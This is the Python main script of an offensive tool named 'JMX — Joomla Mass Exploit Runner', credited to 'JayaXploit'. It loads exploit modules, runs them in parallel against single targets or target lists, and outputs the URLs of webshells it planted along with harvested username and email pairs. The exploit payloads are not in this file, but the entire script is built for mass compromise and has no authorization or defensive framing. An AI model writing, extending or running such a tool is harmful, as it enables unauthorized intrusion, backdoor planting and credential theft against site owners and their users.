#!/usr/bin/env python3
"""
JMX — Joomla Mass Exploit Runner

Runs every function in function/ against one or more targets.
Output is the webshell URL(s) that were successfully planted.

Usage:
    python main.py -u https://target.com
    python main.py -u target.com -v
    python main.py -l targets.txt -t 10
    python main.py -u target.com -f cve_2026_61424 -f cve_2026_56290
    python main.py -l targets.txt -o shells.txt

Output:
    stdout  : shell URLs (one per line) — pipe-friendly
    stderr  : banner + progress bar + status (suppressed with -q)
"""

import argparse
import importlib
import os
import pkgutil
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from typing import List, Optional


# ─── ansi ───

class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    C = "\033[96m"
    D = "\033[90m"
    W = "\033[97m"
    BD = "\033[1m"
    E = "\033[0m"


def _c(color, text):
    return "%s%s%s" % (color, text, C.E)


# ─── banner ───

BANNER = r"""
     ██╗███╗   ███╗██╗  ██╗
     ██║████╗ ████║╚██╗██╔╝
██   ██║██╔████╔██║ ╚███╔╝
╚█████╔╝██║╚██╔╝██║ ██╔██╗
 ╚════╝ ╚═╝ ╚═╝ ╚═╝╚═╝  ╚═╝
"""


def print_banner(func_count: int, target_count: int):
    """Print colored banner + info line."""
    lines = BANNER.strip("\n").split("\n")
    for line in lines:
        # gradient-ish: cyan for the top, blue for the bottom
        print(_c(C.C, line), file=sys.stderr)
    print(file=sys.stderr)
    print("  %s  %s" % (
        _c(C.C + C.BD, "JMX"),
        _c(C.D, "— Joomla Mass Exploit Runner"),
    ), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.D, "CreatedBy :"),
        _c(C.G + C.BD, "JayaXploit"),
    ), file=sys.stderr)
    print("  %s  %d function(s) × %d target(s)" % (
        _c(C.D, "Load      :"), func_count, target_count,
    ), file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)
    print(file=sys.stderr)


# ─── progress bar ───

def progress_bar(done: int, total: int, width: int = 20,
                 prefix: str = "", suffix: str = "") -> str:
    """Render [#####--------]46% style bar (no trailing newline)."""
    if total <= 0:
        pct = 0.0
    else:
        pct = done / total * 100.0
    filled = int(width * done / total) if total else 0
    if filled > width:
        filled = width
    bar = "#" * filled + "-" * (width - filled)
    line = "[%s]%d%%" % (bar, int(pct))
    if prefix:
        line = prefix + " " + line
    if suffix:
        line = line + " " + suffix
    return line


class Progress:
    """Thread-safe single-line progress bar writer (stderr)."""

    def __init__(self, total: int, width: int = 20, quiet: bool = False):
        self.total = total
        self.done = 0
        self.width = width
        self.quiet = quiet
        self.lock = threading.Lock()
        self._last_len = 0

    def tick(self, prefix: str = "", suffix: str = ""):
        with self.lock:
            self.done += 1
            self._draw(prefix, suffix)

    def _draw(self, prefix: str = "", suffix: str = ""):
        if self.quiet:
            return
        # color the bar: green < 50%, yellow < 90%, green at 100%
        pct = (self.done / self.total * 100.0) if self.total else 0.0
        if pct >= 100:
            bar_color = C.G + C.BD
        elif pct >= 90:
            bar_color = C.G
        elif pct >= 50:
            bar_color = C.Y
        else:
            bar_color = C.C
        raw = progress_bar(self.done, self.total, self.width)
        colored = _c(bar_color, raw)
        if prefix:
            colored = _c(C.D, prefix) + " " + colored
        if suffix:
            colored = colored + " " + _c(C.M, suffix)
        # pad with spaces to clear previous, based on raw length
        visible_len = len(raw) + (len(prefix) + 1 if prefix else 0) + \
            (len(suffix) + 1 if suffix else 0)
        pad = max(0, self._last_len - visible_len)
        sys.stderr.write("\r\033[K" + colored + (" " * pad))
        sys.stderr.flush()
        self._last_len = visible_len

    def finish(self, msg: str = ""):
        if self.quiet:
            return
        with self.lock:
            sys.stderr.write("\r\033[K")
            if msg:
                sys.stderr.write(msg + "\n")
            sys.stderr.flush()


# ─── function discovery ───

@dataclass
class FuncInfo:
    name: str
    vuln_id: str
    vuln_name: str
    timeout: int
    module: object


def discover_functions(pkg_name: str = "function") -> List[FuncInfo]:
    """Import every module under `function/` that exposes exploit()."""
    out = []
    try:
        pkg = importlib.import_module(pkg_name)
    except ImportError as e:
        print(_c(C.R, "[!] cannot import package '%s': %s" % (pkg_name, e)),
              file=sys.stderr)
        return out

    pkg_path = getattr(pkg, "__path__", None)
    if not pkg_path:
        print(_c(C.R, "[!] '%s' is not a package" % pkg_name), file=sys.stderr)
        return out

    for modinfo in pkgutil.iter_modules(pkg_path):
        if modinfo.name.startswith("_"):
            continue
        full = "%s.%s" % (pkg_name, modinfo.name)
        try:
            mod = importlib.import_module(full)
        except Exception as e:
            print(_c(C.Y, "[!] skip %s: import failed: %s" % (full, e)),
                  file=sys.stderr)
            continue
        if not hasattr(mod, "exploit") or not callable(mod.exploit):
            continue
        out.append(FuncInfo(
            name=modinfo.name,
            vuln_id=getattr(mod, "VULN_ID", modinfo.name),
            vuln_name=getattr(mod, "VULN_NAME", modinfo.name),
            timeout=int(getattr(mod, "DEFAULT_TIMEOUT", 15)),
            module=mod,
        ))
    out.sort(key=lambda f: f.vuln_id)
    return out


# ─── result handling ───

@dataclass
class TargetResult:
    target: str
    shells: List[str] = field(default_factory=list)
    data: List[dict] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)
    ran: int = 0
    hits: int = 0


def run_one_function(func: FuncInfo, target: str, timeout: int,
                     verbose: bool) -> dict:
    """Call one exploit() safely. Never raises."""
    try:
        return func.module.exploit(target, timeout=timeout) or {}
    except TypeError:
        try:
            return func.module.exploit(target) or {}
        except Exception as e:
            return {"success": False, "rce": False, "target": target,
                    "vuln": func.vuln_id, "output": "", "details": {},
                    "error": "exploit raised: %s" % e}
    except Exception as e:
        return {"success": False, "rce": False, "target": target,
                "vuln": func.vuln_id, "output": "", "details": {},
                "error": "exploit raised: %s" % e}


def process_target(target: str, funcs: List[FuncInfo],
                   timeout_override: Optional[int],
                   progress: Progress, verbose: bool,
                   out_lock: threading.Lock) -> TargetResult:
    """Run every function against one target. Sequential per target."""
    tr = TargetResult(target=target)
    for func in funcs:
        to = timeout_override if timeout_override is not None else func.timeout
        res = run_one_function(func, target, to, verbose)
        tr.ran += 1

        shell = (res.get("details") or {}).get("shell_url")
        data = (res.get("details") or {}).get("data") or []
        rce = bool(res.get("rce"))
        err = res.get("error")

        if shell:
            tr.hits += 1
            if shell not in tr.shells:
                tr.shells.append(shell)
            with out_lock:
                print(shell, flush=True)
            if verbose:
                tag = _c(C.G + C.BD, "RCE") if rce else _c(C.Y, "UP ")
                sys.stderr.write("\r\033[K  %s %-14s %s %s\n"
                                 % (_c(C.G, "[+]"), func.vuln_id, shell, tag))
                sys.stderr.flush()
        elif data:
            tr.hits += 1
            tr.data.extend(data)
            with out_lock:
                for d in data:
                    user = d.get("username", "?")
                    email = d.get("email", "?")
                    print("%s:%s" % (user, email), flush=True)
            if verbose:
                sys.stderr.write("\r\033[K  %s %-14s %s\n"
                                 % (_c(C.C, "[*]"), func.vuln_id,
                                    _c(C.C, "%d credential(s)" % len(data))))
                sys.stderr.flush()
        elif err and verbose:
            sys.stderr.write("\r\033[K  %s %-14s %s\n"
                             % (_c(C.D, "[-]"), func.vuln_id,
                                _c(C.D, (err or "")[:80])))
            sys.stderr.flush()

        progress.tick(prefix=target, suffix=func.vuln_id)

    return tr


# ─── summary ───

def print_summary(results: List[TargetResult], elapsed: float,
                  target_count: int, func_count: int,
                  output_file: Optional[str], quiet: bool):
    if quiet:
        return
    shells = sum(len(r.shells) for r in results)
    creds = sum(len(r.data) for r in results)
    print(file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.G + C.BD, "DONE"),
        _c(C.D, "in %.1fs" % elapsed),
    ), file=sys.stderr)
    print("  %s  %d" % (_c(C.D, "targets  :"), target_count), file=sys.stderr)
    print("  %s  %d" % (_c(C.D, "functions:"), func_count), file=sys.stderr)
    print("  %s  %s" % (
        _c(C.D, "shells   :"),
        _c(C.G + C.BD, str(shells)),
    ), file=sys.stderr)
    if creds:
        print("  %s  %s" % (
            _c(C.D, "creds    :"),
            _c(C.C + C.BD, str(creds)),
        ), file=sys.stderr)
    if output_file:
        print("  %s  %s" % (_c(C.D, "saved    :"), output_file), file=sys.stderr)
    print(_c(C.D, "  " + "─" * 60), file=sys.stderr)
    if shells or creds:
        print("  %s" % _c(C.G, "results printed above ↑ (stdout is clean)"),
              file=sys.stderr)
    else:
        print("  %s" % _c(C.R, "no shells, no creds — target(s) not vulnerable"),
              file=sys.stderr)


# ─── main ───

def parse_args(argv=None):
    p = argparse.ArgumentParser(
        prog="JMX",
        description="JMX — Joomla Mass Exploit Runner (CreatedBy: JayaXploit)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  python main.py -u https://target.com\n"
            "  python main.py -l targets.txt -t 10 -o shells.txt\n"
            "  python main.py -u target.com -f cve_2026_61424 -f cve_2026_56290\n"
            "  python main.py -u target.com -v\n"
            "  python main.py --list-functions\n"
        ),
    )
    src = p.add_mutually_exclusive_group(required=True)
    src.add_argument("-u", "--url", help="single target (host or URL)")
    src.add_argument("-l", "--list", help="file with targets (one per line)")

    p.add_argument("-f", "--function", action="append", default=None,
                   metavar="NAME",
                   help="run only this function (repeatable)")
    p.add_argument("-t", "--threads", type=int, default=5,
                   help="parallel targets (default: 5)")
    p.add_argument("--timeout", type=int, default=None,
                   help="override per-request timeout for all functions")
    p.add_argument("-o", "--output", help="also write shell URLs to this file")
    p.add_argument("-v", "--verbose", action="store_true",
                   help="print per-function status to stderr")
    p.add_argument("-q", "--quiet", action="store_true",
                   help="suppress banner, progress bar, summary")
    p.add_argument("--list-functions", action="store_true",
                   help="list discovered functions and exit")
    return p.parse_args(argv)


def load_targets(url: Optional[str], list_path: Optional[str]) -> List[str]:
    targets = []
    if url:
        targets.append(url.strip())
    if list_path:
        try:
            with open(list_path, "r", encoding="utf-8", errors="replace") as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        targets.append(line)
        except OSError as e:
            print(_c(C.R, "[!] cannot read %s: %s" % (list_path, e)),
                  file=sys.stderr)
            sys.exit(2)
    seen = set()
    out = []
    for t in targets:
        k = t.rstrip("/").lower()
        if k not in seen:
            seen.add(k)
            out.append(t)
    return out


def main(argv=None) -> int:
    args = parse_args(argv)

    funcs = discover_functions("function")
    if not funcs:
        print(_c(C.R, "[!] no exploit functions found in function/"),
              file=sys.stderr)
        return 2

    if args.list_functions:
        print(_c(C.C + C.BD, "Discovered functions:"))
        for f in funcs:
            print("  %-14s  %s" % (_c(C.C, f.vuln_id), f.vuln_name))
        return 0

    if args.function:
        wanted = set(args.function)
        funcs = [f for f in funcs if f.vuln_id in wanted or f.name in wanted]
        if not funcs:
            print(_c(C.R, "[!] no matching functions for %s" % ", ".join(wanted)),
                  file=sys.stderr)
            return 2

    targets = load_targets(args.url, args.list)
    if not targets:
        print(_c(C.R, "[!] no targets"), file=sys.stderr)
        return 2

    # banner (skipped in quiet mode)
    if not args.quiet:
        print_banner(len(funcs), len(targets))
        for f in funcs:
            print("  %s  %s" % (_c(C.C, f.vuln_id),
                                _c(C.D, f.vuln_name)), file=sys.stderr)
        print(file=sys.stderr)

    total_tasks = len(funcs) * len(targets)
    progress = Progress(total_tasks, quiet=args.quiet)
    out_lock = threading.Lock()

    file_handle = None
    if args.output:
        try:
            file_handle = open(args.output, "a", encoding="utf-8")
        except OSError as e:
            print(_c(C.R, "[!] cannot open %s for writing: %s" % (args.output, e)),
                  file=sys.stderr)
            return 2

    results: List[TargetResult] = []
    start = time.time()

    try:
        if len(targets) == 1:
            tr = process_target(targets[0], funcs, args.timeout,
                                progress, args.verbose, out_lock)
            results.append(tr)
        else:
            with ThreadPoolExecutor(max_workers=args.threads) as ex:
                futures = {
                    ex.submit(process_target, t, funcs, args.timeout,
                              progress, args.verbose, out_lock): t
                    for t in targets
                }
                for fut in as_completed(futures):
                    try:
                        results.append(fut.result())
                    except Exception as e:
                        t = futures[fut]
                        print(_c(C.R, "[!] %s crashed: %s" % (t, e)),
                              file=sys.stderr)
    except KeyboardInterrupt:
        progress.finish(_c(C.Y, "[!] interrupted"))
        if file_handle:
            file_handle.close()
        return 130

    elapsed = time.time() - start

    if file_handle is not None:
        seen = set()
        for r in results:
            for s in r.shells:
                if s not in seen:
                    seen.add(s)
                    file_handle.write(s + "\n")
        file_handle.close()

    progress.finish()
    print_summary(results, elapsed, len(targets), len(funcs),
                  args.output, args.quiet)

    total_shells = sum(len(r.shells) for r in results)
    total_data = sum(len(r.data) for r in results)
    return 0 if (total_shells or total_data) else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print(_c(C.Y, "\n[!] interrupted"), file=sys.stderr)
        sys.exit(130)